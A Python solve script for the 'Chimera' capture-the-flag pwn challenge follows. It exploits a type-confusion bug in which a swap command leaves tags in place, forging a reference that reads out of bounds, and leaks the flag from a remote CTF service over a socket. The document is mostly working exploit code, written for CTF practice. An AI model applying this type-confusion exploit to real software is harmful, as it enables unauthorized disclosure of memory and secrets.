#!/usr/bin/env python3
"""Chimera (pwn, 200) — swap leaves tags behind (type confusion -> OOB read).

Slot r lives at 0xc040 + r*0x10 = { u32 tag; u64 value } (tag 0=INT, 1=REF).
Cells[] is a 4096-entry u64 arena at 0x4040; the FLAG is loaded into cells[1024]
on startup.  `ref` only accepts 0 <= i < 0x40 and `read` requires tag==1 plus
value < 0x1000 -- but `swap` exchanges only the *value* words and never the
tags.  So swapping a REF slot with an INT slot leaves the REF tag in place and
installs an arbitrary (checked-but-too-large) index, e.g. 1024.

    ref 0 0        # slot0 = REF 0        (tag=1, value=0)
    int 1 1024     # slot1 = INT 1024     (tag=0, value=1024)
    swap 0 1       # slot0 = tag1/value1024  <-- forged REF
    read 0         # -> cell=<8 flag bytes>
"""
import socket
import struct
import sys
import time

HOST = "ctf.schlisa.org"
PORT = 32533

BANNER_LINES = 9


class Conn:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=15)
        self.buf = b""
        for _ in range(BANNER_LINES):
            self.line()

    def line(self):
        while b"\n" not in self.buf:
            d = self.s.recv(4096)
            if not d:
                raise EOFError("connection closed")
            self.buf += d
        ln, _, self.buf = self.buf.partition(b"\n")
        return ln.decode("latin1")

    def cmd(self, text):
        time.sleep(0.25)  # be gentle with the live wrapper
        self.s.sendall((text + "\n").encode())
        return self.line()


def read_cell(c, idx):
    """Forge REF idx into slot 0 and read it. Uses slot 3 as scratch."""
    assert c.cmd("int 3 %d" % idx) == "ok"
    assert c.cmd("swap 0 3") == "ok"
    out = c.cmd("read 0")
    if not out.startswith("cell="):
        raise RuntimeError("unexpected: %r" % out)
    return int(out[5:])


def leak(c, start, count):
    data = b""
    for i in range(start, start + count):
        data += struct.pack("<q", read_cell(c, i))
    return data


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else HOST
    port = int(sys.argv[2]) if len(sys.argv) > 2 else PORT
    c = Conn(host, port)
    assert c.cmd("ref 0 0") == "ok"
    raw = leak(c, 1024, 8)
    c.cmd("quit")
    flag = raw.split(b"\x00")[0].decode("latin1")
    print(flag)
    return 0


if __name__ == "__main__":
    sys.exit(main())
